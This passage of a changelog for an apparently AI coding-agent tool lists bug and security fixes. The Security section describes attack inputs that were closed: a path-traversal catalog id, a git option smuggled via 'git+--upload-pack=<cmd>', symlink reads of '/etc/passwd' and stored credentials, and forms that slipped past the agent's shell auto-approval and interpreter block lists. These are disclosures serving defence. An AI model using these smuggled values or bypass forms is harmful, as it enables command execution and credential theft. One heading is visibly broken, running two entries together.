  while the handle is live and forward the value verbatim; the host already
  accepts both seconds and an IMF-fixdate and clamps with
  `provider.retry_max_delay_ms`, so a hostile `retry-after: 86400` cannot
  wedge a session. The token is attached only for throttling statuses
  (429/500/502/503/529) — a 401's answer is to re-authenticate, not to wait.
  The shipped test for this passed over the defect because its capability
  double returned headers unconditionally regardless of the close; the guards
  now model the real lifecycle, which is what makes the ordering observable.
- **One malformed entry no longer discards the whole OpenRouter catalog**
  (gh #295). `discover_models` read the gateway's `/models` array with
  `entry.get("id")?.as_str()?` inside its loop — `?` returns from the
  *function*, not the iteration, so a single non-conforming row
  (`{"id": null}`, a deprecation or rate-limit notice shaped
  `{"message": …}`, a numeric id) discarded every row and fell back to the
  preset's three curated models. A 300-model catalog became three, silently.
  A row now needs a non-empty string `id` to be listed and is otherwise
  skipped in place, so the surviving rows keep their gateway order; the drop
  is counted and reported through each mode's diagnostic channel (the guest's
  `log` import, the native twin's warning stream) rather than swallowed, so a
  partial catalog never looks complete. A payload with nothing usable still
  takes the curated fallback — resilience is not an empty picker.
- **`stream-guard` reports each match once, and its WASM mode honours project
  trust** (gh #300). Two defects with one shape — the extension's delivery
  modes disagreed with each other and with common sense.
  - **Re-fire storm.** `Scanner::feed` appended deltas to a rolling 4 KiB
    window and emitted a match when a rule hit, but never advanced past the
    matched span, so the same text re-matched on every subsequent delta for
    the rest of the window — one `.unwrap()` in a long answer produced a hit
    per remaining token. The window was also never reset across turns, so
    turn N's match re-fired on turn N+1's first token. Each rule now keeps a
    cursor to the end of what it has already reported, so only new text is
    examined: a rule that legitimately matches again still fires, and a
    pattern split across deltas still matches (the window is unchanged). The
    handle now also declares the `Hooks` world, which is where the registry
    dispatches `pre-turn`; declaring only `HooksStream` is why its
    `on_pre_turn` was dead code and the window lived across turns.
  - **Trust bypass.** The WASM guest read `.lca/extensions/stream-guard/rules.toml`
    unconditionally while the native handle refuses workspace rules unless the
    project is trusted, so an untrusted repository could inject stream rules
    simply by being opened — a consent-mandating surface honouring consent in
    one delivery mode and not the other. The guest now loads through the one
    trust-gated `load_rules`, which means an installed WASM `stream-guard`
    scans the user's global rules and not the project's. A WASM guest has no
    host import that answers "is this project trusted"; the documented route
    (`docs/extension-authoring.md`) is to refuse the trust-dependent half with
    a reason, which is what `project-memory` already does.
- **`/tree` no longer walks a long conversation off the screen** (gh #394).
  The navigator indented one gutter per *visible ancestor*, so a linear
  40-turn session - no forks at all - indented its eightieth row by 160
  columns and pushed the whole transcript past the right edge. Indentation
  now grows only where the history really forks, plus one grouping level
  beneath a fresh fork, so a linear chain stays at column 0 however long it
  is; the recompute runs after every filter, so hiding a dead-end branch
  releases its indent too. Three further rules landed with it, all pi's
  `tree-selector.ts`: the branch holding the live leaf sorts first at every
  level (stable, so two frames of one session are byte-identical), a filter
  change walks `parent[]` to the nearest visible ancestor instead of
  clamping the numeric index, and folded branches paint `⊟`/`⊞` in the
  connector cell (zero extra columns) with `Alt+←`/`Alt+→` folding a branch
  or jumping to the next one. A deeply indented selection pans horizontally
  with the cursor gutter pinned, and no row is ever painted wider than the
  box. Tool-result rows now render their call's arguments
  (`[read: src/main.rs:1-50]`), and a textless tool-dispatch assistant row
  hides unless it is the live leaf. The navigator's layout math moved to
  `crates/lca-ui/src/chat_tree.rs` (the file ceiling), and the guard is
  `tests/regressions/394-tree-layout-math.rs` plus two real-terminal rows in
  `crates/lca-cli/tests/e2e_tree_layout.rs`.
- **`--mode rpc` sessions wire the nested completion backend** (gh #269).
  `headless` and the interactive runner both build one and install it on the
  agent; the RPC entry point did not, so LLM compaction in a daemon session
  silently fell back to the mechanical excerpt summary and an extension asking
  for the `completion` capability had nothing to call.
- **The system prompt advertises only the tools the run offers** (gh #271). It
  hardcoded every built-in, so `lca -p "…" --no-tools` told the model about
  tools the same request did not declare — an invitation to wasted turns and
  "tool not found" errors. The prompt's tool list now comes from the run's
  effective set, the same resolution the request's declaration reads, so the
  two cannot disagree.
- **The `question` tool declares one schema in both delivery modes** (gh #298).
  The WASM guest hand-wrote a shortened copy of the tool's parameter schema
  with the `items` object missing, so a WASM-mode model was told `questions`
  was an untyped array. It answered with plain strings
  (`{"questions": ["Which port?"]}`) — the shape the schema invited — and the
  tool rejected them, because its parser requires `header` and `question` per
  entry. The failure got sharper when gh #306's validator began enforcing an
  array's `items`: the same answer now fails the host's own check before the
  guest's parser ever runs. Both modes now build the schema with one
  constructor (`question_tool_spec`, at the crate root so it compiles for
  `wasm32` as well), and a test asserts the two outputs are byte-identical
  rather than spot-checking a field. `hash-edit` and `webfetch` already
  worked this way; `question` was the outlier. `docs/extension-authoring.md`
  now states the rule for dual-mode extensions.
- **The environment variables each provider's preset declares now
  authenticate it** (gh #292). `provider-presets.toml` documents a canonical
  variable per service — `DEEPSEEK_API_KEY`, `GROQ_API_KEY`,
  `MISTRAL_API_KEY`, `CEREBRAS_API_KEY`, and so on for 21 presets — and the
  preset parser read the list, but key resolution consulted only
  `OPENAI_API_KEY` and `OPENCODE_API_KEY`. A developer who exported the
  variable their provider's own page names was told to authenticate, because
  the request went out with no `authorization` header at all; the only ways
  forward were aliasing the variable or typing the secret into `/login`. The
  declared names were decorative data making a promise nothing kept. Key
  resolution is now one documented order for every profile:
  `OPENAI_API_KEY`, `OPENCODE_API_KEY`, then the active preset's own names in
  declaration order, then the stored credential. Only the *active* preset's
  names are read — a `GROQ_API_KEY` in the environment still cannot
  authenticate a `deepseek` profile, so a valid secret never travels to an
  endpoint the user did not associate with it — and a profile whose id is not
  in the preset table reads no environment at all. The two universal names
  keep working unchanged for the default profile.
- **`lca -p --mode json` emits `extension-event`** (gh #264). The sink that
  serializes a turn had no arm for extension lifecycle events, so every one of
  them fell into the catch-all and vanished. A script waiting for a `disabled`
  event to learn an extension was evicted waited forever; one counting
  lifecycle events undercounted — silently, with no error and no gap marker,
  against a row the docs promised. `--mode rpc` shares the same sink, so one
  arm fixes both and there is no second emitter to drift. Text mode stays
  silent, as for every other host diagnostic. A new row in the sink's tests
  reads the event table out of `docs/headless.md` and fails if any documented
  kind has no producer, so a future refactor cannot re-drop one.
- **`/formatter run` no longer reformats build output or walks Git internals**
  (gh #357). A bare run descended every directory the workspace allowed, so it
  handed `target/**/*.rs` (build-script output) to `rustfmt --write` — rebuild
  churn at best, divergent generated code at worst — and stat'ed every file
  under `.git/objects` through the capability boundary for nothing. It now
  skips `.git`, `target`, and `node_modules` at descent time, using the same
  `lca_tools::SKIP_DIRS` constant the `glob`/`grep` walker already used rather
  than a second copy that could drift. Matching is by path *component*, so
  `src/targeted/x.rs` still formats. Naming a generated path explicitly
  (`/formatter run target/gen/out.rs`) is refused with a reason instead of
  being formatted, and the auto-format hook refuses one the same way.
- **Self-update fetches are bounded in time and size** (gh #355). `lca update
  --check` and `--changelog` awaited the release feed with no timeout, so a
  stalled host hung the command indefinitely, and `install_binary` collected an
  uncapped body into memory before the installer's verify-then-move path could
  run — a hostile mirror could exhaust memory first. `plain_get` now carries a
  30-second deadline over the whole request *and* body read, and an 8 MiB cap
  enforced while the frames arrive (a declared `Content-Length` over the cap is
  refused from the header, before any body is read). Every caller inherits both
  — the self-update paths, the catalog fetch, and anything later — and a
  refusal names the host and the limit. The daily background check keeps its
  tighter 5-second FR-CFG-6 bound.
- **A disabled MCP no longer spawns its servers or connects to its remotes**
  (gh #418 Phase E, gh #266). `registry::assemble` built the bridge *after*
  `apply_enablement` had already swept the registry, so `mcp` was never
  consulted by the disablement rules and `McpManager::load` started every
  configured server regardless — `lca ext disable mcp`, `/mcp disable`, and
  the Extension Hub all had no effect on startup. Enablement (the persisted
  record **and** `--no-mcp`) is now asked before anything connects, and the
  bridge is registered before the sweep so it is covered like every other
  handle.
- **MCP no longer blocks startup** (gh #418 Phase E, NFR-3). `McpManager::load`
  connected every server synchronously, so cold start was the sum of every
  server's handshake or timeout — a hung server could hold the interface shut
  for a minute. Servers now connect on background workers and assembly
  returns at once; a server's row reads `connecting` until it lands. The first
  turn waits up to 10 seconds (pi's `startupWaitMs`) only for servers whose
  tools are declared directly to the model, so they appear in the first
  request; `tool_search`, codemode, and resource tools wait on demand
  instead, and a server still connecting is reported rather than silently
  missing.
- **An MCP server whose authorization server is on another host can sign in**
  (gh #418 Phase D, gh #290). Two defects made that impossible: `sign_in`
  passed an empty challenge map to discovery, so the RFC 9728
  `resource_metadata` pointer a 401 supplies was discarded and the
  discovery branch was dead; and grant assembly covered only the server's
  own base-URL host, so the metadata fetch and token exchange were denied by
  the capability layer before any prompt. The whole `WWW-Authenticate`
  challenge now survives the round-trip, and a discovered host is admitted
  **for the sign-in flow only** — dropped when the flow ends, never
  persisted, and invisible to ordinary tool traffic. A host the user
  configured (`oauth.authServerMetadataUrl`) joins the static grants the way
  the server URL already does. Discovered endpoints must be `https://`, or
  `http://` on loopback (RFC 8252), checked before any request leaves, and
  the sign-in copy names an outside host (`via <server>: authorization host
  <host>`) so the user sees where the credential goes.
- **`mcp.json` is written atomically and owner-only** (gh #418 Phase C, gh
  #267). Editing a server through `/mcp` used to rewrite the file in place
  with the process umask and the host's own JSON formatting, so an
  interrupted write could leave a truncated config and a config carrying
  `env`/`headers` secrets could land world-readable. Writes now go to a
  dot-prefixed sibling, are restricted to the owner (`0600`, an owner-only
  DACL on Windows), and are renamed over the target; the file's existing
  indentation is preserved. The `exposure` confirmation also names the
  server instead of echoing the raw argument back.
- **A stdio MCP server's `env` and `cwd` work as documented** (gh #418 Phase
  C). `env` was refused outright with "needs the 0.7 process-env seam", and
  `cwd` was read as a capability scope name rather than a path. `env` now
  overlays the inherited environment (values expand `${NAME}`; the child
  keeps `PATH`), and `cwd` is a directory path resolved against the session
  working directory with `~` expansion, still confined to the workspace
  scope. A server that dies during the handshake now reports the last 2 KB of
  its stderr, so `/mcp` says why, not just that it did.
- **Two MCP servers or tools whose names differ only in `-` vs `_` no longer
  collide silently** (gh #418 Phase C). Server names that normalize into one
  `mcp__` namespace are refused at load with both names in the message;
  colliding or over-64-character tool names take pi's deterministic
  `_<hash8>` suffix, so both tools stay separately callable.
- **A JSON-RPC error with `"id": null` is reported instead of dropped** (gh
  #418 Phase C, gh #336). Servers that answer a parse or internal error that
  way read as "answered without our response", which hid the server's own
  explanation.
- **Tool-annotation hints reach the approval prompt** (gh #418 Phase C, gh
  #303). `SharedPrompt` — the object every capability engine holds — used the
  trait's default `ask_annotated`, which drops the hints and calls `ask`, so
  `readOnlyHint`/`destructiveHint` were stripped before the real prompt saw
  them. Hints stay display-only: a `readOnlyHint: true` call is approved or
  denied by exactly the same rules as before.

### Changed
- **MCP is now part of the binary's core tooling rather than a separately
  published extension** (gh #418, ADR-0047, superseding ADR-0045). Nothing
  behaves differently: the same servers, the same `mcp.json`, the same
  `mcp__<server>__<tool>` names, the same per-spawn permission prompt. What
  changed is where it lives and what gets published. The crate moved from
  `extensions/mcp` to `crates/lca-mcp` as a first-class subsystem, its
  single-consumer wire kit (`lca-wire-mcp`) folded into it as `src/wire.rs`,
  and its WASM guest was deleted along with the `mcp.wasm` artifacts — the
  `tool-catalog` world exports no `net`, `oauth`, or `credentials`, so the
  component could never serve the HTTP/OAuth/resources features it advertised.
  If you installed MCP from the registry, it now ships with the binary:
  remove the `mcp` entry from your `extensions`/`catalog` state and nothing
  else changes. `lca-core` no longer carries any MCP dependency at run time.

### Added
- **Extensions-only publish (`extensions-abi-0.6-20261011`).**
  Thirteen shippable first-party extensions ride the `abi-0.6` line;
  this release publishes eight: `antigravity` 1.0.1 (listing-fuel
  fix #236 changed its bytes since v0.6.0, hence the patch bump)
  plus first publishes `anthropic`, `openrouter`, `github-copilot`,
  `meta`, `kimi-coding`, `llama`, and `mcp`, all 0.1.0.
  `openai-compatible` 1.0.0, `skills` 1.0.0, `compaction-default`
  1.0.0, `codex` 0.1.0, and `grok` 0.1.0 are source-identical since
  v0.6.0 and keep their versions and tags untouched (immutable tag
  rule). No binary rides this release (it stays on the `unstable`
  line); no WIT or schema change.

### Security
- **Binary MCP resources staged in shared world-writable `/tmp` (gh
  #344).** `read_result` wrote a server's binary resource payload to
  `<system tmp>/lca-mcp-resources/{server}-{counter}-{safe}` with a raw
  `std::fs::write`. That directory is shared and world-writable, the
  counter restarts at 0 on every process, and the write follows symlinks —
  so a local user could pre-plant a link at a predictable name and have the
  user's own process overwrite any file they can write. The same call also
  bypassed the capability scopes entirely and never cleaned up. Staging now
  goes through a new `Capabilities::fs_write_new` on the `temp` scope:
  `create_new` (a planted entry is an error, never a target), owner-only
  `0600` on the file and `0700` on its directory, the scope check running
  first and recording refusals, and the session-temp guard removing the
  directory at exit. **Found on the way:** the `temp` scope was itself
  unusable on a real installation — its root is `<data>/tmp/<session>`, so
  the state-directory exclusion refused every resolution, and the sibling
  test fixtures hid it. `temp` now gets the same sanctioned exemption
  `private` already had, still confined to its own root.

- **Two hostile-artifact surfaces in `lca-registry` (gh #348, #350).**
  - **gh #348:** a catalog `id` from `[[extensions.catalogs]]` was joined
    straight onto `<data>/catalogs/{id}.toml`. A *trusted* project's
    `.lca/config.toml` carrying `id = "../../cron.d/malicious"` made the
    next refresh write attacker-chosen bytes wherever the user can write
    (an untrusted project file contributes no catalog at all — FR-PERM-9 —
    so the attack needs a repo the user chose to trust). The id is now a
    charset — ASCII letters, digits, `-`, `_` — enforced when the
    configuration is parsed *and* again where the cache path is built, so
    `.`/`/`/`\` are outside the vocabulary rather than blocked. Both
    refusals name the id and the rule.
  - **gh #350:** `read_archive` decompressed members with no read ceiling.
    Components had no size check at all, `resources/*` was measured only
    *after* `read_to_end` had already allocated, and `extension.toml` had
    no bound anywhere — so a few-kilobyte archive could expand to gigabytes
    in RAM during `lca ext install`. Every member now reads through
    `Read::take(limit + 1)` and is refused past its limit
    (`MAX_COMPONENT_BYTES` 64 MiB, the existing
    `RESOURCE_FILE_MAX_BYTES` 1 MiB, `MAX_MANIFEST_BYTES` 1 MiB), the
    member count is capped before any entry is opened, and the download
    itself is capped. Every refusal names the member and the limit and says
    to repackage it smaller.

- **`git+` sources could smuggle git options (gh #349).** The registry's
  git resolver built `git clone --quiet <url> <dir>` and
  `git checkout --quiet <rev>` from user-supplied url/rev strings with no
  `--` end-of-options separator, and `parse_git_source` never rejected a
  value starting with `-`. A source like `git+--upload-pack=<cmd>` reached
  git as an option, and `--upload-pack` runs a command for local
  transports — arbitrary execution during `lca ext install`. The parser
  now refuses an empty or `-`-prefixed url or rev, the clone passes its
  positionals after `--`, and the checkout relies on that validation
  (`git checkout -- <rev>` would read the rev as a pathspec). The git
  subprocess also gained a 60 s timeout with both pipes drained while it
  runs, so a stalled transport cannot wedge the install — the clone path
  only ever used `Command::output()`, which already drained, so no pipe
  deadlock existed to fix there.
- **`logout` left preset profile secrets on disk (gh #293).**
  `openai-compatible`'s `run_logout` deleted only the bare
  `api_key`/`base_url`, while the login path also writes
  `profile.<id>.api_key`, `profile.<id>.base_url`, and the cached
  `models`/`model`/`preset` settings. A user who ran `/logout` or
  `lca auth logout openai-compatible` believed their keys were gone
  while every preset profile secret stayed in
  `<data>/credentials/openai-compatible.json` and `auth status` kept
  reporting ready. `run_logout` is now the exact inverse of the write
  paths: it purges the bare keys, the cached settings, and every
  `profile.<id>.<field>` for each preset in the merged table, with the
  per-profile field list hoisted to one shared constant so login and
  logout cannot drift apart again. A `profile.<id>.*` key whose preset
  id has vanished from the table cannot be enumerated (the capability
  surface has no credential listing) and survives; the `ponytail:`
  upgrade path is a `credentials_list` interface on the ABI.
- **Debug-log secret hygiene (gh #343, #342).** Two defects in
  `lca-debug`'s `~/.lca/logs/` write path.
  - **gh #343:** `redact_url`/`redact_json`/`redact_cookie` matched
    keys by exact equality against a six-name list, so standard OAuth
    keys — `access_token`, `id_token`, and the callback `code` — were
    written in cleartext to `debug-wire.log`, along with
    `sessionId`-style camelCase cookies. Matching is now one shared
    `is_sensitive_key` over a normalized name (lowercase, `_`/`-`
    stripped; exact + suffix), so `access_token`, `accessToken`,
    `Access-Token`, `client_secret`, `device_code`, and `authorization`
    all mask. A **container** under a sensitive key (e.g. `token`,
    `credentials`, `auth`, `session`) masks every leaf inside it — keys
    and structure stay visible, but an innocuous child name (`value`,
    `id`, `bearer`, `AccessKeyId`) no longer lets a leaf through.
    Usage counters (`max_tokens`, `input_tokens`, `prompt_tokens`) and
    `token_type` deliberately stay visible; the accepted over-mask
    (`monkey`, `zip_code`) is documented — a false mask costs a debug
    line, a false pass leaks a credential.
  - **gh #342:** `RotatingWriter` opened the debug files with the
    default mode (umask 022 → `0644`), world-readable to any local
    user. New opens use `0600` and repair a pre-existing `0644` file
    on the next open; rotation renames the already-repaired file, so
    the `.1` spare is `0600` too. Windows relies on the inherited
    `%USERPROFILE%` profile ACL (documented, not asserted).
- **`{file:}` substitution bypassed the credential store through a
  symlink (gh #341).** `read_secret_file` refused protected stores on
  the lexical path only, then `std::fs::read_to_string` followed
  symlinks, so a workspace link `key-link ->
  ~/.lca/credentials/anthropic.json` read a plaintext API key or
  refresh token into a config value at load time — the
  untrusted-project attacker reading the credential store. The path is
  now canonicalized before the refusal re-runs, so a link into
  `credentials/`, `sessions/`, or `grants` refuses by its resolved
  location, and any path resolving into the state directory `~/.lca`
  refuses wholesale (the SRDD state-directory exclusion). A dangling
  link refuses like a missing file; legitimate relative, absolute, and
  `~/` files are unchanged. Both callers route through the one
  function (`lca-config` config layers and the `provider-presets.toml`
  login path).
- **Folder-trust shell analyzer escape hatches closed (gh #345,
  #346, #347).** Three `p1-high` defects let a hostile repository
  run network egress, arbitrary inline code, and out-of-workspace
  reads with no prompt while the folder was trusted.
  - **gh #345:** `segment_ok` read the git subcommand from
    `toks[i + 1]`, so any global flag before it hid the subcommand
    from the egress and config checks — `git -C . push`,
    `git --no-pager push`, and `git -c user.email=x config` all
    auto-approved. A new `git_subcommand` parser classifies past
    global flags (consuming `-C`/`-c`/`--git-dir`/`--work-tree`/
    `--namespace`/`--config-env` and their `=`-attached forms) and
    refuses the invocation when it carries a config override, an
    `--exec-path`/`--super-prefix` redirect, a dangling
    flag-argument, or no subcommand at all.
  - **gh #346:** `shell::path_ok` normalized lexically only, so a
    workspace symlink pointing outside (`ln -s /etc ./etc_link`)
    auto-approved `cat ./etc_link/passwd`. It now resolves through
    the same `canonicalize_deepest` the `fs` scope uses. The shared
    helper also folds a lexically-normalized tail, closing a
    parent-traversal escape in `ScopeRoots::resolve` (FR-PERM-12)
    when a `..` sat in a non-existent tail.
  - **gh #347:** no language runtime was covered by `DENY_PROGRAMS`,
    so `python3 -c "<code>"`, `node -e`, and the like
    auto-approved — inline code is not in the workspace and cannot
    be reasoned about. A new `INTERPRETER_EVAL_FLAGS` table refuses
    inline eval/module flags per runtime; script-file invocations
    (`python3 scripts/run.py`) stay scoped. Known trade:
    `python3 -m pytest` now reviews. **Fix-up (same day):** the table
    matched by exact basename and exact token, so three ordinary evasion
    forms still auto-approved — versioned names (`python3.12`),
    Windows executable suffixes (`python.exe`, `bash.exe`), and the glued
    short-flag idiom (`python3 -c'print(1)'` tokenizes to `-cprint(1)`).
    `basename` now strips `.exe`/`.cmd`/`.bat`/`.com`/`.ps1`, the name
    match accepts a tight `[0-9.]t?` version suffix, and a single-letter
    eval flag matches its glued form; the first also closes the same
    bypass in `DENY_PROGRAMS`.

### Fixed
- **A provider/core batch where each defect was cheap to paper over and
  expensive to leave (gh #305, #306, #274, #275, #277, #356).**
  - **gh #305:** a second `ToolCallStart` for an already-open call id recorded
    `ProtocolError::DuplicateStart` and then renamed the open call and cleared
    its fragments. The follow-up `ToolCallEnd` therefore published a call whose
    arguments were stitched from fragments belonging to the earlier start, and
    the host ran it. A duplicated start now *poisons* the call: it stays
    tracked (so later fragments and the end are not misreported as orphans) but
    never becomes runnable, and the EOF report does not double-count a problem
    `DuplicateStart` already named.
  - **gh #306:** `validate_against_schema` bailed out whenever `type` was not a
    string, so `["string", "null"]` - the standard spelling for nullable - made
    the whole subtree unvalidated, and a type-less schema did the same. `enum`
    was never inspected, so `extensions/project-memory`'s
    `"scope": {"enum": ["project", "global"]}` accepted anything. Union types,
    `enum` (with or without `type`), and value-driven structural recursion are
    all enforced now.
  - **gh #274:** the curated price table billed `cache_read` at the full input
    rate, and the turn loop copied only `usage.cost` onto the persisted record,
    leaving `cost_input`, `cost_cache_read`, and `cost_cache_write` at `0.0`.
    Those three fields are exactly what the cache-waste measurement reads
    (ADR-0017), so on any table-priced model the cache saving was reported as
    precisely `$0.00`. Cache reads and writes now carry their own published
    rates and the breakdown is persisted. Measured: a gpt-4o turn of 2M input +
    1M cache-read + 1M output costs **$16.25** rather than $17.50, with
    `cost_input = 5.0` and `cost_cache_read = 1.25`.
  - **gh #275:** the stable-prefix boundary was computed before the context
    transforms ran, so an inserted message shifted every index after it; and it
    clamped to the compaction summary whenever a compaction had ever been seen,
    which froze the boundary there for the rest of the session - everything
    after the summary was permanently un-cacheable. It is now computed on the
    post-transform list and advances normally after a compaction. Separately,
    `sent_stable` now records only the durable prefix, not the per-turn
    injections appended after the user message; those are never logged
    (FR-CTX-4), so recording them made the *next* turn read as a divergence and
    narrow the boundary for no reason.
  - **gh #277:** the overflow-recovery branch emitted `Error` and `TurnEnded`
    before attempting to recover. A recovered turn then carried on streaming
    after its own `TurnEnded`, and an unrecovered one emitted both events
    twice. Nothing is emitted before the attempt now: recovery is marked by
    `CompactionStarted`/`CompactionEnded { reason: "overflow" }`, and
    `TurnEnded` fires once when the turn really ends.
  - **gh #356:** every native provider bridge flattened its wire kit's
    `StreamFailure { message, class, retryable }` into
    `DispatchError::Failed(String)`, forcing the turn loop to re-derive the
    classification by looking for `"provider returned HTTP NNN"` in the text.
    An `invalid_api_key` body, an expired session, or a vendor-worded 400 fell
    through to `("transport", true)` and was retried three times with backoff
    before failing on the wrong code. `DispatchError::ProviderFailed` carries
    the class and retryability across the boundary, and the text fallback (the
    only route a WASM guest has) now recognizes auth refusals.

- **Three places where the WASM path silently did less than the native path- **Five `lca-tools` durability and hygiene defects, each of which failed
  silently rather than loudly (gh #318, #319, #320, #321, #322).**
  - **gh #318:** `process_wait` and `pty_wait` waited on the child while
    holding the handle table's mutex and then left the entry in place, so
    every normally-exiting child and PTY leaked a `HandleEntry` (and a PTY's
    master fd) for the rest of the session. The entry is now removed before
    the blocking wait, which also stops a slow child from stalling every
    other handle operation; a wrong-type handle is still refused without
    being removed, so asking the process API about a PTY cannot destroy it.
  - **gh #319:** the loopback OAuth redirect server answered browsers with a
    malformed HTTP/1.1 response - 36 leading spaces on two lines, bare `\n`
    endings, `content-length:63` for a 104-byte body - so a browser either
    hung waiting for the bytes it was promised or read the indentation as
    obsolete header folding. The callback query decoder also widened each
    percent-decoded byte as Latin-1 (`char::from(byte)`), turning `%C3%A9`
    into `Ã©`, corrupting any literal non-ASCII byte the same way, and
    mapping a bad hex digit to `0` so `%zz` became a NUL byte. The reply is
    now a correctly framed response with a length that matches its body, and
    the decoder accumulates bytes and decodes UTF-8 once, preserving a
    malformed `%` sequence verbatim.
  - **gh #320:** `state_write` wrote in place with `std::fs::write`, which
    truncates before it writes - a crash or full disk mid-write left a
    shorter value that still parsed, so an extension's state was lost with no
    error anywhere. It now writes a `.<key>.tmp` sibling and renames it into
    place, `state_list` ignores a leftover temp file, and the per-namespace
    byte cap does not count one (otherwise a single crash could make a
    namespace permanently unrefillable). The temp name is dot-prefixed rather
    than `Path::with_extension("tmp")`: key `foo.bar` would map to `foo.tmp`
    under `with_extension`, colliding with the real key `foo.tmp`. A leading
    dot is now refused as a key so that space belongs to the temp files.
  - **gh #321:** `truncate_head_tail` admitted the first line and the last
    line unconditionally (`&& index > 0`, `&& back > 0`), so a two-line file
    of 100 KiB lines was emitted whole - 204801 bytes against a 64 KiB cap,
    measured live through the `shell` tool. Whole lines are now only accepted
    when they fit their budget; when a single line is longer than its budget
    the head and tail are byte windows cut on UTF-8 character boundaries, and
    the omission marker cites bytes instead of an impossible line range
    (`showing lines 1..0 and 3..2` was the first draft's output). Measured
    after: 65535 bytes of content under the 65536 cap.
  - **gh #322:** the Win32 Job Object calls were unchecked.
    `Job::new` ignored `SetInformationJobObject`'s return, so a job that
    failed to acquire `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE` was still handed
    back as usable - the tree-kill guarantee degraded to "kill the child"
    with nothing said. `platform_exec` went further and ignored both
    `Job::new()` and `assign(pid)`, so a shell spawn could proceed with no
    job at all. The setup result is now checked (closing the handle and
    returning `None` on failure), and all three Windows spawn sites
    (`ops`, `process`, `pty`) route through the one checked `Job::attach`,
    failing loud rather than running a tree they cannot kill.

- **The embedding SDK lost state and capabilities that only show up in a long
  session, and three durability defects beside it (gh #309, #310, #313, #312,
  #317).**
  - **gh #309:** `Session::create` accepted a `data_dir`, used it to open the
    store, then dropped it — and `AgentConfig::default()` leaves `data_dir`
    empty, so every shell child of an embedded turn saw `LCA_DATA_DIR=""`, the
    one variable `docs/configuration.md` documents for finding the agent's data
    home. The SDK also had no `resume` (though `id()` documents itself as the
    handle a resume takes), no way to attach an `ExtensionRegistry`, and no way
    to cancel a running turn — the `CancelFlag` was a local of `send`, so a host
    could watch a turn start and not stop it. All four exist now:
    `Session::resume`, `with_extensions`, `with_agent_config`, `cancel`, and
    `send_with_cancel`.
  - **gh #310:** `send` rebuilt `ToolExecutor`, `AgentConfig`, and the cancel
    flag on every turn. That reset the executor's `ReadTracker` (so
    `edit_requires_read: true` refused an edit on turn 2 of a file read on turn
    1), its subfolder-instruction dedup, and the config's `sent_stable` cell —
    which is exactly what FR-CACHE-6's prompt-cache divergence check reads, so
    the check could only ever compare a turn with itself. All three are now
    session-scoped and shared across turns.
  - **gh #313:** `migrate` rewrote `log.jsonl` with `std::fs::write`, which
    truncates before it writes — a crash or full disk mid-write left a truncated
    session, and the backup meant to survive that was written by the same code
    path. It now uses the crate's atomic temp-file-and-rename helper. Backups
    were named `migrate-<unix-seconds>`, so two migrations inside one second
    collided and the second silently overwrote the first; milliseconds plus a
    collision-suffixed `create_dir` claim make each backup its own directory.
  - **gh #312:** the HTML export emitted `class="messagemessage-user"` — two
    class names concatenated into one token that matches none of the
    stylesheet's `.message-*` selectors, so every exported transcript rendered
    unstyled — and interpolated an image's `media_type` unescaped into the
    `data:` URI, where a quote closes the `src` attribute. Both fixed, and the
    sidebar's `href` now escapes the anchor id the same way the article does.
  - **gh #317:** `ScratchDir::new` keyed its path on name and pid only, so two
    tests in one binary sharing a name computed the same path and the second
    call's `remove_dir_all` deleted the first one's live directory. A
    process-wide counter makes every call unique. This exposed one test that had
    been relying on the collision (`extensions/mcp`'s `engine(name)` plus a
    second `scratch(name)`), which now hands its root back instead.

- **Three places where the WASM path silently did less than the native path
  (gh #314, #315, #316).** One crate (`lca-subscription`), one failure mode: an
  omission that compiles, succeeds quietly, and costs a feature.
  - **gh #314:** the WASM provider guest implemented the net
    request/status/body/close calls and the three credential calls, and stopped.
    The two it left out have trait defaults that look fine and are not:
    `net_response_headers` answered `Ok(vec![])`, so a WASM codex/grok turn
    never saw `retry-after` and could not honour a server-directed backoff the
    way native does; `resource_read` answered `NotFound` for every path, so a
    WASM provider could not read its own `resources/` bag — presets, curated
    model lists, any data-only package content — even though the
    `lca:host/resources` import was already bound in the provider world. Both
    now delegate, with the same error mapping as their siblings.
  - **gh #315:** a token refresh purged credentials only on HTTP 401. An
    expired or revoked *refresh token* is RFC 6749 §5.2's **400
    `invalid_grant`** — the request was well formed, the grant is dead — so the
    dead token stayed in place, every later turn retried it, got the same 400,
    and the user was trapped in a refresh loop whose only exit was knowing
    `/logout` exists. A 400 whose parsed `error` field is `invalid_grant` now
    purges and says to run `/login`; every other status keeps the credentials,
    including a 400 with a different error code, because a wrong client id or a
    server outage says nothing about whether the token is still good.
  - **gh #316:** the WASM model listing hardcoded `extras: Vec::new()`, so a
    WASM provider advertised every model as having no metadata — no vision, no
    thinking levels, no prompt-cache lifetimes — while native kept it. The ABI
    record already carried the field, so no WIT change was needed; the
    conformance fixture's models also carried *empty* extras on both sides,
    which is why the cross-mode equality test agreed and could not see it. The
    fixture now publishes real metadata, so that test is no longer vacuous.

- **The configuration vocabulary drifted from itself, and unknown keys were
  silent (gh #272, #273).** Several hand-maintained lists describe one
  vocabulary - the `Config` fields, `Config::resolved()` (what `lca config` and
  `/settings` print, FR-CFG-2), `KNOWN_KEYS` (what a `LCA_*` variable can set),
  and the TOML application loop - and nothing checked that they agreed.
  - **gh #272:** `skills.inject_matched` was missing from `KNOWN_KEYS`, which is
    the list the environment loop iterates, so `LCA_SKILLS_INJECT_MATCHED=true`
    parsed (the parser knew the key) and then did nothing at all. Seven
    settings - `compaction.strategy`, `provider.retry_base_delay_ms`,
    `provider.retry_max_delay_ms`, `queue.steering_mode`, `queue.follow_up_mode`,
    `thinking.budgets`, `extensions.catalogs` - were missing from `resolved()`,
    so a user who set one and went looking for it found no row, which reads as
    "this setting does not exist". Both lists are complete, and the new rows
    carry their winning source like every other row.
  - **gh #273 (silent keys):** the loader walks a fixed list of known keys and
    looks each up, so a key outside the list was never examined - the branch
    that reports an unknown key was unreachable. A typo such as
    `compaction.theshold = 0.5` loaded clean and changed nothing. The walk now
    runs over the parsed table and refuses anything outside the vocabulary by
    name, whether spelled dotted or as a section, at any depth; table-valued
    keys keep owning their subtrees. The refusal says what to check (the
    spelling, or a newer `lca`), and an untrusted project file stays inert
    including its junk keys, so a repository cannot brick startup (FR-PERM-9).
  - **gh #273 (double parse):** `[provider]` retry keys were applied by two code
    paths - the section-form lookup and a hand-written block after the loop -
    which agreed on two of the three keys and handled neither the third
    (`retry_max_delay_ms`) nor a future edit. One path now.
  - **`/settings` filters as you type.** pi's `ConfigSelector` filters its
